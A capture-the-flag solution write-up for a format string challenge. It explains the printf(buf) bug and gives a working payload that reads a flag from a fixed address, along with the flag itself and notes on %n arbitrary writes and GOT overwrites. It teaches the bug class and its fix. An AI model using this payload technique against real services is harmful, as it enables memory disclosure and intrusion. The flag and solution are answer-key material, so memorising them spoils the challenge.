# Greeting Service — solution

```
rectf26{f0rm4t_5tr1ng_wr1t3s_y0ur_0wn_4rg5}
```

## 1. The bug

```c
printf("hello, ");
printf(buf);      /* user input used as a format string */
puts("");
```

`printf` trusts `buf` to describe what it should print. Send `%p` and it prints
a value from the stack; send `%s` and it treats a stack value as an address and
prints the string there.

## 2. Find your buffer

Send `ZZZZZZZZ.%p.%p.%p...` and count the outputs until `0x5a5a5a5a5a5a5a5a`
appears — that is the first 8 bytes of your input. Here it is variadic slot 6,
so slot 7 is the next 8 bytes.

The binary has no PIE, so `flagbuf` has a fixed address, straight out of the
symbol table:

```bash
nm dist/fmt | grep flagbuf      # 0000000000404080 B flagbuf
```

## 3. The part everyone gets wrong first

The obvious payload is

```python
p64(0x404080) + b"%7$s"
```

It prints four bytes and stops. The address contains NUL bytes, and `printf`
stops reading the format string at the first NUL — so the `%7$s` was never
reached. Put the specifier first and let the address follow it:

```python
b"%7$s".ljust(8, b"|") + p64(0x404080)
```

Now slot 7 holds the pointer and the format string is valid.

```
hello, rectf26{f0rm4t_5tr1ng_wr1t3s_y0ur_0wn_4rg5}||||@@
```

## 4. What this class of bug really is

A format string is a tiny language, and passing user data to `printf` means the
user writes that language. `%s` becomes an arbitrary read; `%n` becomes an
arbitrary write — the same primitive that turns "leak the flag" into "overwrite
a GOT entry". The fix is `printf("%s", buf)` and never `printf(buf)`.

Modern compilers help: `-Wformat-security` warns on exactly this. It is worth
noticing that the bug survived here because the call is *technically* valid
C — it takes a `const char *`.

## 5. Reproducing

```bash
docker compose up -d --build      # or: ./solution/run.sh
python3 solution/solve.py --port 8105
```

## References

* OWASP, *Format string attack*:
  <https://owasp.org/www-community/attacks/Format_string_attack>
* Scut / team TESO, *Exploiting Format String Vulnerabilities* (2001) — still
  the reference text: <https://cs155.stanford.edu/papers/formatstring-1.2.pdf>
* MITRE, CWE-134 *Use of Externally-Controlled Format String*:
  <https://cwe.mitre.org/data/definitions/134.html>
* `printf(3)` man page, the `%n` and positional-argument sections:
  <https://man7.org/linux/man-pages/man3/printf.3.html>
